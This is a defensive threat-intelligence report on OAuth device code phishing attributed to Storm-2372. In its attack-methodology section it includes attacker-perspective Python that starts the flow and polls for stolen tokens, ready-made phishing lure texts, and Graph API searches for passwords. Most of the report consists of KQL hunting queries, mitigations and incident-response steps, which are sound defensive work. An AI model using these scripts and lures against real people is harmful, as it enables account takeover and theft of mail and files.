# Device Code Phishing: Complete Technical Analysis

> **Classification:** TLP:CLEAR  
> **Last Updated:** November 2025  
> **MITRE ATT&CK:** T1528, T1550.001, T1566.002

---

## Table of Contents

1. [Executive Summary](#executive-summary)
2. [Technical Background](#technical-background)
3. [Attack Methodology](#attack-methodology)
4. [Threat Actor Analysis](#threat-actor-analysis)
5. [Detection Engineering](#detection-engineering)
6. [Hunting Queries](#hunting-queries)
7. [Mitigation Strategies](#mitigation-strategies)
8. [Incident Response](#incident-response)
9. [References](#references)

---

## Executive Summary

Device Code Phishing represents one of the most significant evolutions in identity-based attacks observed in 2024-2025. This technique exploits the OAuth 2.0 Device Authorization Grant (RFC 8628)—a legitimate authentication flow designed for input-constrained devices—to harvest authentication tokens without requiring password theft or MFA bypass exploits.

### Key Characteristics

| Attribute | Value |
|-----------|-------|
| **Attack Vector** | Social engineering via messaging (Teams, Signal, WhatsApp, Email) |
| **Target Assets** | OAuth access tokens, refresh tokens, Primary Refresh Tokens (PRT) |
| **MFA Impact** | Complete bypass—MFA protects the authentication, not the token |
| **Token Validity** | Access tokens: 1 hour; Refresh tokens: up to 90 days |
| **Detection Difficulty** | High—uses legitimate Microsoft infrastructure |
| **Attribution** | Storm-2372 (Russia), multiple Russian APT clusters |

### Why This Attack is Critical

1. **Legitimate Infrastructure:** Victims authenticate at `microsoft.com/devicelogin`—a real Microsoft domain
2. **No Malicious URLs:** Phishing emails contain only legitimate Microsoft URLs and alphanumeric codes
3. **MFA is Irrelevant:** The victim completes MFA normally; attackers receive tokens post-authentication
4. **Persistent Access:** Refresh tokens enable access for months without re-authentication
5. **Low Detection Rate:** Most organizations don't monitor device code flows

---

## Technical Background

### OAuth 2.0 Device Authorization Grant (RFC 8628)

The Device Authorization Grant was designed to solve a specific problem: how do you authenticate users on devices with limited input capabilities (smart TVs, IoT devices, CLI tools)?

#### Legitimate Use Cases

- Authenticating Azure CLI (`az login`)
- Signing into streaming apps on smart TVs
- Authenticating PowerShell modules (MSAL.PS)
- IoT device provisioning

#### Protocol Flow (Legitimate)

```
┌─────────────────┐                              ┌─────────────────┐
│   Input-Limited │                              │   Authorization │
│      Device     │                              │      Server     │
└────────┬────────┘                              └────────┬────────┘
         │                                                │
         │ (1) POST /devicecode                           │
         │     client_id=<app_id>                         │
         │     scope=openid offline_access                │
         │────────────────────────────────────────────────>
         │                                                │
         │ (2) Response:                                  │
         │     device_code: "GMMh..."                     │
         │     user_code: "ABCD1234"                      │
         │     verification_uri: "microsoft.com/devicelogin"
         │     expires_in: 900                            │
         │<────────────────────────────────────────────────
         │                                                │
         │ (3) Display to user:                           │
         │     "Go to microsoft.com/devicelogin"          │
         │     "Enter code: ABCD1234"                     │
         │                                                │
┌────────┴────────┐                              ┌────────┴────────┐
│      User       │                              │   Authorization │
│   (on phone)    │                              │      Server     │
└────────┬────────┘                              └────────┬────────┘
         │                                                │
         │ (4) Navigate to verification_uri               │
         │     Enter user_code                            │
         │────────────────────────────────────────────────>
         │                                                │
         │ (5) Authenticate (username + password + MFA)   │
         │────────────────────────────────────────────────>
         │                                                │
         │ (6) Grant consent to application               │
         │────────────────────────────────────────────────>
         │                                                │
┌────────┴────────┐                              ┌────────┴────────┐
│   Input-Limited │                              │   Authorization │
│      Device     │                              │      Server     │
└────────┬────────┘                              └────────┬────────┘
         │                                                │
         │ (7) Poll: POST /token                          │
         │     device_code=<device_code>                  │
         │     grant_type=urn:ietf:params:oauth:grant-type:device_code
         │────────────────────────────────────────────────>
         │                                                │
         │ (8) Response (after user completes auth):      │
         │     access_token: "eyJ..."                     │
         │     refresh_token: "0.AR..."                   │
         │     id_token: "eyJ..."                         │
         │<────────────────────────────────────────────────
         │                                                │
```

#### Key Protocol Properties

| Property | Value | Security Implication |
|----------|-------|---------------------|
| Device code validity | ~15 minutes | Attack window is time-limited |
| User code format | 6-9 alphanumeric characters | Easy to communicate via any channel |
| Polling interval | 5 seconds (default) | Detectable traffic pattern |
| Token delivery | To whoever holds the device_code | **Critical vulnerability** |

### Microsoft Entra ID Implementation

Microsoft's implementation of the device code flow includes:

- **Endpoint:** `https://login.microsoftonline.com/{tenant}/oauth2/v2.0/devicecode`
- **Token Endpoint:** `https://login.microsoftonline.com/{tenant}/oauth2/v2.0/token`
- **Verification URI:** `https://microsoft.com/devicelogin`
- **Supported Scopes:** Most Microsoft Graph and Azure scopes

#### Token Types Obtained

1. **Access Token (JWT)**
   - Short-lived (typically 1 hour)
   - Contains user claims and scope
   - Used for API authorization

2. **Refresh Token**
   - Long-lived (up to 90 days with activity)
   - Used to obtain new access tokens
   - **Primary target for attackers**

3. **ID Token (if openid scope requested)**
   - Contains user identity information
   - Used for identification, not authorization

---

## Attack Methodology

### Attack Chain Overview

```
┌──────────────────────────────────────────────────────────────────────────┐
│                        DEVICE CODE PHISHING ATTACK CHAIN                 │
└──────────────────────────────────────────────────────────────────────────┘

Phase 1: Reconnaissance & Setup
├── Identify target organization and individuals
├── Register or identify suitable OAuth application
└── Prepare phishing infrastructure and lures

Phase 2: Device Code Generation
├── Initiate device code request to Microsoft
├── Receive device_code, user_code, verification_uri
└── Note expiration time (~15 minutes)

Phase 3: Social Engineering Delivery
├── Craft convincing lure (Teams meeting, secure document, etc.)
├── Deliver via email, Teams, Signal, WhatsApp
└── Include user_code and microsoft.com/devicelogin URL

Phase 4: Victim Authentication
├── Victim navigates to legitimate Microsoft URL
├── Victim enters attacker-provided user_code
├── Victim authenticates with credentials + MFA
└── Victim grants consent (if prompted)

Phase 5: Token Harvesting
├── Attacker polls /token endpoint
├── Upon victim authentication, receives tokens
├── Access token + Refresh token obtained
└── Attacker has authenticated access

Phase 6: Post-Compromise Operations
├── Access email via Microsoft Graph API
├── Search for sensitive keywords (passwords, credentials)
├── Download files from OneDrive/SharePoint
├── Register attacker-controlled device for PRT
├── Establish persistence via inbox rules
└── Lateral movement via internal phishing
```

### Detailed Phase Analysis

#### Phase 1: Reconnaissance & Setup

**Target Selection:**
- Government officials, diplomats, NGO workers
- Defense contractors and cleared personnel
- Energy sector executives
- Healthcare and research institutions
- IT administrators with privileged access

**Application Selection:**
Attackers may use:
1. **Legitimate Microsoft applications** (e.g., Microsoft Office, Azure CLI)
2. **Custom-registered multi-tenant applications**
3. **Compromised third-party applications**

```python
# Example: Initiating device code flow (attacker's perspective)
import requests

tenant = "common"  # Multi-tenant for any organization
client_id = "d3590ed6-52b3-4102-aeff-aad2292ab01c"  # Microsoft Office

response = requests.post(
    f"https://login.microsoftonline.com/{tenant}/oauth2/v2.0/devicecode",
    data={
        "client_id": client_id,
        "scope": "offline_access openid profile Mail.Read Mail.ReadWrite Files.ReadWrite.All"
    }
)

data = response.json()
print(f"User Code: {data['user_code']}")
print(f"Verification URI: {data['verification_uri']}")
print(f"Device Code: {data['device_code']}")  # Keep secret - used for polling
print(f"Expires in: {data['expires_in']} seconds")
```

#### Phase 2: Social Engineering Lures

**Observed Lure Themes (Storm-2372):**

1. **Microsoft Teams Meeting Invitations**
   ```
   Subject: Invitation to Teams Meeting - Q4 Strategy Discussion
   
   You've been invited to a Microsoft Teams meeting.
   
   To join, please authenticate your device:
   1. Go to: https://microsoft.com/devicelogin
   2. Enter code: ABCD1234
   
   This is required for secure access to the meeting.
   ```

2. **Encrypted Message Notifications**
   ```
   Subject: [Secure] Encrypted message from John Smith
   
   You have received an encrypted message.
   
   To decrypt and read:
   1. Visit: https://microsoft.com/devicelogin  
   2. Enter your secure code: WXYZ9876
   ```

3. **Document Sharing Notifications**
   ```
   Subject: Document shared with you: "Budget_2025_CONFIDENTIAL.xlsx"
   
   To access this protected document:
   1. Navigate to: https://microsoft.com/devicelogin
   2. Verification code: QWER5678
   ```

4. **IT Support / Security Verification**
   ```
   Subject: Action Required: Verify your account
   
   As part of our security upgrade, please verify your identity:
   1. Go to: microsoft.com/devicelogin
   2. Enter code: ASDF4321
   
   — IT Security Team
   ```

#### Phase 3: Token Polling & Harvesting

```python
# Attacker polling for token (simplified)
import time
import requests

device_code = "GMMhmH..."  # From initial request
client_id = "d3590ed6-52b3-4102-aeff-aad2292ab01c"
interval = 5  # Polling interval in seconds

while True:
    response = requests.post(
        f"https://login.microsoftonline.com/common/oauth2/v2.0/token",
        data={
            "grant_type": "urn:ietf:params:oauth:grant-type:device_code",
            "client_id": client_id,
            "device_code": device_code
        }
    )
    
    data = response.json()
    
    if "access_token" in data:
        print("[+] SUCCESS! Tokens obtained:")
        print(f"Access Token: {data['access_token'][:50]}...")
        print(f"Refresh Token: {data['refresh_token'][:50]}...")
        break
    elif data.get("error") == "authorization_pending":
        print("[-] Waiting for user to authenticate...")
        time.sleep(interval)
    elif data.get("error") == "expired_token":
        print("[!] Device code expired. Attack failed.")
        break
    else:
        print(f"[!] Error: {data.get('error_description')}")
        break
```

#### Phase 4: Post-Compromise Operations

**Storm-2372 Observed Behaviors:**

1. **Email Reconnaissance:**
   ```
   GET https://graph.microsoft.com/v1.0/me/messages?$search="password"
   GET https://graph.microsoft.com/v1.0/me/messages?$search="admin"
   GET https://graph.microsoft.com/v1.0/me/messages?$search="credentials"
   GET https://graph.microsoft.com/v1.0/me/messages?$search="vpn"
   GET https://graph.microsoft.com/v1.0/me/messages?$search="mfa"
   ```

2. **File Access:**
   ```
   GET https://graph.microsoft.com/v1.0/me/drive/root/children
   GET https://graph.microsoft.com/v1.0/me/drive/items/{id}/content
   ```

3. **Internal Phishing:**
   - Use compromised account to send device code phishing emails internally
   - Higher trust = higher success rate

4. **Device Registration (PRT Acquisition):**
   - Register attacker-controlled device to victim's tenant
   - Obtain Primary Refresh Token for persistent access

---

## Threat Actor Analysis

### Storm-2372

| Attribute | Details |
|-----------|---------|
| **Attribution** | Russia (medium confidence) |
| **Active Since** | August 2024 (first observed) |
| **Target Sectors** | Government, NGOs, Defense, Telecoms, Energy, Health, Education |
| **Target Regions** | Europe, North America, Middle East, Africa |
| **Primary Technique** | Device Code Phishing |

#### Tactics, Techniques, and Procedures (TTPs)

**Initial Access:**
- Spear-phishing via email
- Direct messaging via Teams, Signal, WhatsApp
- Impersonation of officials, diplomats, colleagues

**Social Engineering Themes:**
- Microsoft Teams meeting invitations
- Secure document access
- Account verification requests
- International cooperation meeting invites

**Post-Compromise:**
- Microsoft Graph API for email/file access
- Keyword searches: "password", "admin", "credentials", "secret"
- Device registration for PRT acquisition
- Internal lateral phishing

**Infrastructure:**
- VPS providers (DigitalOcean, OVH, Hetzner)
- US-based mobile proxy IPs (AT&T, Verizon)
- Tor exit nodes
- Python-based tooling (`python-requests` user agent)

### Related Threat Actors

| Actor | Technique Overlap | Notes |
|-------|-------------------|-------|
| UTA0304 | Device Code Phishing | Targeted NGOs with Visual Studio theme |
| UTA0307 | Device Code Phishing | EU Parliament impersonation |
| Midnight Blizzard | OAuth Abuse | Broader Microsoft targeting |

---

## Detection Engineering

### Detection Strategy

Device code phishing detection requires a multi-signal approach:

```
┌────────────────────────────────────────────────────────────────┐
│                    DETECTION LAYERS                             │
├────────────────────────────────────────────────────────────────┤
│ 1. Authentication Telemetry (SigninLogs)                       │
│    ├── AuthenticationProtocol == "deviceCode"                  │
│    ├── Suspicious user agents                                  │
│    └── Anomalous IP/location patterns                          │
├────────────────────────────────────────────────────────────────┤
│ 2. Behavioral Indicators                                       │
│    ├── Impossible travel post-device-code-auth                 │
│    ├── Graph API reconnaissance patterns                       │
│    └── Rapid token usage from VPS infrastructure              │
├────────────────────────────────────────────────────────────────┤
│ 3. Post-Compromise Indicators                                  │
│    ├── New device registration                                 │
│    ├── Inbox rule creation                                     │
│    └── Mass email/file download                                │
└────────────────────────────────────────────────────────────────┘
```

### Key Indicators of Compromise

#### Authentication Indicators

| Indicator | Field | Value/Pattern |
|-----------|-------|---------------|
| Device code flow | AuthenticationProtocol | `deviceCode` |
| Automation user agents | UserAgent | `python-requests`, `axios`, `curl`, `Go-http-client` |
| Empty browser info | DeviceDetail.browser | Empty or "Other" |
| VPS ASNs | AutonomousSystemNumber | AS14061, AS16276, AS24940, etc. |

#### Behavioral Indicators

| Indicator | Detection Logic |
|-----------|-----------------|
| Impossible travel | Different location within 2 hours of device code auth |
| Token polling | Multiple 50097 (pending) results followed by success |
| Keyword searches | Graph API `/messages?$search=` with sensitive terms |
| Mass download | High volume of Graph API GET requests post-auth |

#### Post-Compromise Indicators

| Indicator | Detection Logic |
|-----------|-----------------|
| Device registration | AuditLogs: "Add device" within hours of device code auth |
| Inbox rules | OfficeActivity: "New-InboxRule" with forwarding/deletion |
| Internal phishing | EmailEvents: Outbound emails with device code lures |

---

## Hunting Queries

### Query 1: Device Code Authentication Detection

```kusto
// Detect all device code flow authentications with risk indicators
SigninLogs
| where TimeGenerated > ago(24h)
| where AuthenticationProtocol == "deviceCode"
| extend DeviceBrowser = tostring(DeviceDetail.browser)
| extend DeviceOS = tostring(DeviceDetail.operatingSystem)
| extend RiskIndicators = bag_pack(
    "EmptyBrowser", DeviceBrowser == "" or DeviceBrowser == "Other",
    "SuspiciousUserAgent", UserAgent has_any ("python", "curl", "wget", "Go-http"),
    "VPSInfrastructure", AutonomousSystemNumber in ("AS14061", "AS16276", "AS24940"),
    "HighRiskSignin", RiskLevelDuringSignIn in ("medium", "high")
)
| extend RiskScore = toint(RiskIndicators.EmptyBrowser) + 
                     toint(RiskIndicators.SuspiciousUserAgent) * 2 + 
                     toint(RiskIndicators.VPSInfrastructure) * 2 +
                     toint(RiskIndicators.HighRiskSignin) * 3
| project 
    TimeGenerated,
    UserPrincipalName,
    IPAddress,
    Location,
    AppDisplayName,
    UserAgent,
    DeviceBrowser,
    AutonomousSystemNumber,
    RiskScore,
    RiskIndicators,
    ResultType,
    ResultDescription
| where RiskScore >= 2 or ResultType == 0
| order by RiskScore desc, TimeGenerated desc
```

### Query 2: Post-Authentication Graph API Reconnaissance

```kusto
// Detect sensitive keyword searches following device code authentication
let DeviceCodeUsers = SigninLogs
| where TimeGenerated > ago(7d)
| where AuthenticationProtocol == "deviceCode"
| where ResultType == 0
| summarize AuthTime = min(TimeGenerated) by UserPrincipalName;
MicrosoftGraphActivityLogs
| where TimeGenerated > ago(7d)
| join kind=inner DeviceCodeUsers on $left.UserId == $right.UserPrincipalName
| where TimeGenerated > AuthTime
| where RequestUri has_any ("/messages", "/mailFolders", "/me/drive")
| where RequestUri has_any ("$search", "$filter")
| extend SearchTerm = extract(@"\$search=""?([^""&]+)""?", 1, RequestUri)
| where SearchTerm has_any (
    "password", "credential", "secret", "admin", "root",
    "mfa", "2fa", "token", "key", "vpn", "ssh", "api",
    "aws", "azure", "certificate", "private"
)
| project 
    TimeGenerated,
    UserId,
    RequestMethod,
    RequestUri,
    SearchTerm,
    ResponseStatusCode,
    IPAddress,
    AuthTime
| order by TimeGenerated asc
```

### Query 3: Impossible Travel Correlation

```kusto
// Detect location anomalies following device code authentication
let DeviceCodeEvents = SigninLogs
| where TimeGenerated > ago(24h)
| where AuthenticationProtocol == "deviceCode"
| where ResultType == 0
| project 
    DeviceCodeTime = TimeGenerated,
    UserPrincipalName,
    DeviceCodeIP = IPAddress,
    DeviceCodeLocation = Location,
    DeviceCodeASN = AutonomousSystemNumber;
SigninLogs
| where TimeGenerated > ago(24h)
| where ResultType == 0
| join kind=inner DeviceCodeEvents on UserPrincipalName
| where TimeGenerated > DeviceCodeTime
| where TimeGenerated < DeviceCodeTime + 2h
| where IPAddress != DeviceCodeIP
| extend LocationMatch = Location == DeviceCodeLocation
| where LocationMatch == false
| extend TimeDeltaMinutes = datetime_diff('minute', TimeGenerated, DeviceCodeTime)
| project 
    UserPrincipalName,
    DeviceCodeTime,
    DeviceCodeIP,
    DeviceCodeLocation,
    DeviceCodeASN,
    SubsequentTime = TimeGenerated,
    SubsequentIP = IPAddress,
    SubsequentLocation = Location,
    SubsequentASN = AutonomousSystemNumber,
    TimeDeltaMinutes,
    AppDisplayName
| order by TimeDeltaMinutes asc
```

### Query 4: Device Registration Post-Compromise

```kusto
// Detect new device registrations following device code authentication
let SuspiciousAuth = SigninLogs
| where TimeGenerated > ago(7d)
| where AuthenticationProtocol == "deviceCode"
| where ResultType == 0
| project AuthTime = TimeGenerated, UserPrincipalName, AuthIP = IPAddress;
AuditLogs
| where TimeGenerated > ago(7d)
| where OperationName has_any (
    "Add device",
    "Register device", 
    "Add registered owner to device",
    "Add registered users to device"
)
| extend TargetUser = tostring(TargetResources[0].userPrincipalName)
| extend DeviceId = tostring(TargetResources[0].id)
| extend DeviceName = tostring(TargetResources[0].displayName)
| join kind=inner SuspiciousAuth on $left.TargetUser == $right.UserPrincipalName
| where TimeGenerated between (AuthTime .. AuthTime + 6h)
| project
    RegistrationTime = TimeGenerated,
    TargetUser,
    DeviceId,
    DeviceName,
    OperationName,
    AuthTime,
    AuthIP,
    TimeDeltaMinutes = datetime_diff('minute', TimeGenerated, AuthTime)
| order by TimeDeltaMinutes asc
```

### Query 5: Comprehensive Threat Hunting

```kusto
// Multi-signal correlation for device code phishing compromise
let TimeWindow = 7d;
// Get device code authentications
let DeviceCodeAuth = SigninLogs
| where TimeGenerated > ago(TimeWindow)
| where AuthenticationProtocol == "deviceCode"
| where ResultType == 0
| project 
    EventTime = TimeGenerated,
    UserPrincipalName,
    IPAddress,
    Location,
    EventType = "DeviceCodeAuth",
    Details = strcat("App: ", AppDisplayName, " | UA: ", UserAgent);
// Get Graph API activity
let GraphActivity = MicrosoftGraphActivityLogs
| where TimeGenerated > ago(TimeWindow)
| where RequestUri has_any ("/messages", "/drive", "/files")
| project
    EventTime = TimeGenerated,
    UserPrincipalName = UserId,
    IPAddress,
    Location = "",
    EventType = "GraphAPIAccess",
    Details = strcat(RequestMethod, " ", RequestUri);
// Get device registrations
let DeviceReg = AuditLogs
| where TimeGenerated > ago(TimeWindow)
| where OperationName has "device"
| extend UserPrincipalName = tostring(TargetResources[0].userPrincipalName)
| project
    EventTime = TimeGenerated,
    UserPrincipalName,
    IPAddress = "",
    Location = "",
    EventType = "DeviceRegistration",
    Details = OperationName;
// Get inbox rules
let InboxRules = OfficeActivity
| where TimeGenerated > ago(TimeWindow)
| where Operation has "InboxRule"
| project
    EventTime = TimeGenerated,
    UserPrincipalName = UserId,
    IPAddress = ClientIP,
    Location = "",
    EventType = "InboxRuleChange",
    Details = Operation;
// Combine and correlate
let DeviceCodeUsers = DeviceCodeAuth | distinct UserPrincipalName;
union DeviceCodeAuth, GraphActivity, DeviceReg, InboxRules
| where UserPrincipalName in (DeviceCodeUsers)
| order by UserPrincipalName asc, EventTime asc
| project EventTime, UserPrincipalName, EventType, IPAddress, Location, Details
```

---

## Mitigation Strategies

### Preventive Controls

#### 1. Block Device Code Flow (Recommended)

Most organizations have no legitimate need for device code authentication. Block it via Conditional Access:

```
Conditional Access Policy:
├── Name: "Block Device Code Authentication"
├── Users: All users
├── Exclude: IoT service accounts (if required)
├── Cloud apps: All cloud apps
├── Conditions:
│   └── Authentication flows: Device code flow
└── Grant: Block access
```

**PowerShell Implementation:**
```powershell
# Requires Microsoft.Graph.Identity.SignIns module
$params = @{
    displayName = "Block Device Code Authentication"
    state = "enabled"
    conditions = @{
        users = @{
            includeUsers = @("All")
            excludeGroups = @("<IoT-Service-Accounts-Group-ID>")
        }
        applications = @{
            includeApplications = @("All")
        }
        authenticationFlows = @{
            transferMethods = @("deviceCodeFlow")
        }
    }
    grantControls = @{
        operator = "OR"
        builtInControls = @("block")
    }
}
New-MgIdentityConditionalAccessPolicy -BodyParameter $params
```

#### 2. Restrict OAuth Application Consent

Prevent users from consenting to third-party applications:

```
Azure AD Settings:
├── Enterprise applications → Consent and permissions
├── User consent settings: "Do not allow user consent"
└── Admin consent workflow: Enabled
```

#### 3. Deploy Phishing-Resistant MFA

Device code phishing works because standard MFA protects authentication, not token issuance. Phishing-resistant methods help:

| Method | Effectiveness | Notes |
|--------|--------------|-------|
| FIDO2 Security Keys | High | Requires hardware distribution |
| Windows Hello for Business | High | Requires managed devices |
| Certificate-based Auth | High | Complex PKI requirements |
| Passkeys | High | Emerging standard |

#### 4. Conditional Access: Compliant Device Requirement

Require device compliance for sensitive applications:

```
Conditional Access Policy:
├── Name: "Require Compliant Device"
├── Users: All users
├── Cloud apps: Office 365, Microsoft Graph
├── Conditions:
│   └── Device platforms: All platforms
└── Grant: Require device to be marked as compliant
```

#### 5. Continuous Access Evaluation (CAE)

Enable CAE for near-real-time token revocation:

```
CAE Benefits:
├── Token revocation within minutes (not hours)
├── Location-based policy enforcement
├── Risk signal propagation
└── Reduced token replay window
```

---

## Incident Response

### Immediate Containment (< 1 Hour)

```
┌────────────────────────────────────────────────────────────────┐
│                IMMEDIATE CONTAINMENT ACTIONS                   │
├────────────────────────────────────────────────────────────────┤
│ 1. Revoke all refresh tokens                                   │
│    └── Revoke-MgUserSignInSession -UserId <UPN>               │
│                                                                │
│ 2. Reset user password                                         │
│    └── Even if credentials weren't stolen (precaution)        │
│                                                                │
│ 3. Review and revoke OAuth consents                           │
│    └── Enterprise Apps → User consent → Review grants         │
│                                                                │
│ 4. Check for registered devices                                │
│    └── Remove any unfamiliar devices from Entra ID            │
│                                                                │
│ 5. Review inbox rules                                          │
│    └── Remove forwarding/deletion rules                        │
│                                                                │
│ 6. Enable increased logging                                    │
│    └── Ensure Graph Activity Logs are captured                │
└────────────────────────────────────────────────────────────────┘
```

### PowerShell Remediation Commands

```powershell
# Connect to Microsoft Graph
Connect-MgGraph -Scopes "User.ReadWrite.All", "Directory.ReadWrite.All"

# 1. Revoke all sessions and tokens
$userId = "compromised.user@domain.com"
Revoke-MgUserSignInSession -UserId $userId

# 2. Force password reset
$newPassword = @{
    passwordProfile = @{
        forceChangePasswordNextSignIn = $true
        password = (New-Guid).Guid  # Temporary random password
    }
}
Update-MgUser -UserId $userId -BodyParameter $newPassword

# 3. Get OAuth app consents for user
$consents = Get-MgUserOAuth2PermissionGrant -UserId $userId
$consents | Format-Table ClientId, Scope, ConsentType

# 4. Revoke specific consent (by ID)
# Remove-MgUserOAuth2PermissionGrant -UserId $userId -OAuth2PermissionGrantId <id>

# 5. List user's registered devices
$devices = Get-MgUserRegisteredDevice -UserId $userId
$devices | Format-Table DisplayName, DeviceId, ApproximateLastSignInDateTime

# 6. Remove suspicious device
# Remove-MgDevice -DeviceId <device-id>
```

### Investigation Queries

```kusto
// Full activity timeline for compromised user
let TargetUser = "compromised.user@domain.com";
let InvestigationStart = ago(14d);
union 
(SigninLogs | where TimeGenerated > InvestigationStart | where UserPrincipalName == TargetUser
| extend Source = "SignIn", Details = strcat(AppDisplayName, " from ", IPAddress)),
(AuditLogs | where TimeGenerated > InvestigationStart | where TargetResources has TargetUser or InitiatedBy has TargetUser
| extend Source = "Audit", Details = OperationName),
(OfficeActivity | where TimeGenerated > InvestigationStart | where UserId == TargetUser
| extend Source = "Office", Details = Operation),
(MicrosoftGraphActivityLogs | where TimeGenerated > InvestigationStart | where UserId == TargetUser
| extend Source = "GraphAPI", Details = strcat(RequestMethod, " ", RequestUri))
| project TimeGenerated, Source, Details, ResultType
| order by TimeGenerated asc
```

---

## References

### Primary Sources

1. Microsoft Threat Intelligence. "Storm-2372 conducts device code phishing campaign." Microsoft Security Blog, February 2025.
2. Volexity. "Multiple Russian Threat Actors Targeting Microsoft Device Code Authentication." February 13, 2025.
3. IETF. "RFC 8628 - OAuth 2.0 Device Authorization Grant." August 2019.
4. Microsoft. "Defending against evolving identity attack techniques." Microsoft Security Blog, May 2025.

### Technical References

- [Microsoft Identity Platform: Device Code Flow](https://learn.microsoft.com/en-us/azure/active-directory/develop/v2-oauth2-device-code)
- [Conditional Access: Authentication Flows](https://learn.microsoft.com/en-us/azure/active-directory/conditional-access/concept-conditional-access-conditions)
- [Microsoft Graph Activity Logs](https://learn.microsoft.com/en-us/azure/active-directory/reports-monitoring/concept-microsoft-graph-activity-logs)

### MITRE ATT&CK References

- [T1528 - Steal Application Access Token](https://attack.mitre.org/techniques/T1528/)
- [T1550.001 - Use Alternate Authentication Material: Application Access Token](https://attack.mitre.org/techniques/T1550/001/)
- [T1566.002 - Phishing: Spearphishing Link](https://attack.mitre.org/techniques/T1566/002/)

---

*Document Version: 1.0 | Last Updated: November 2025*
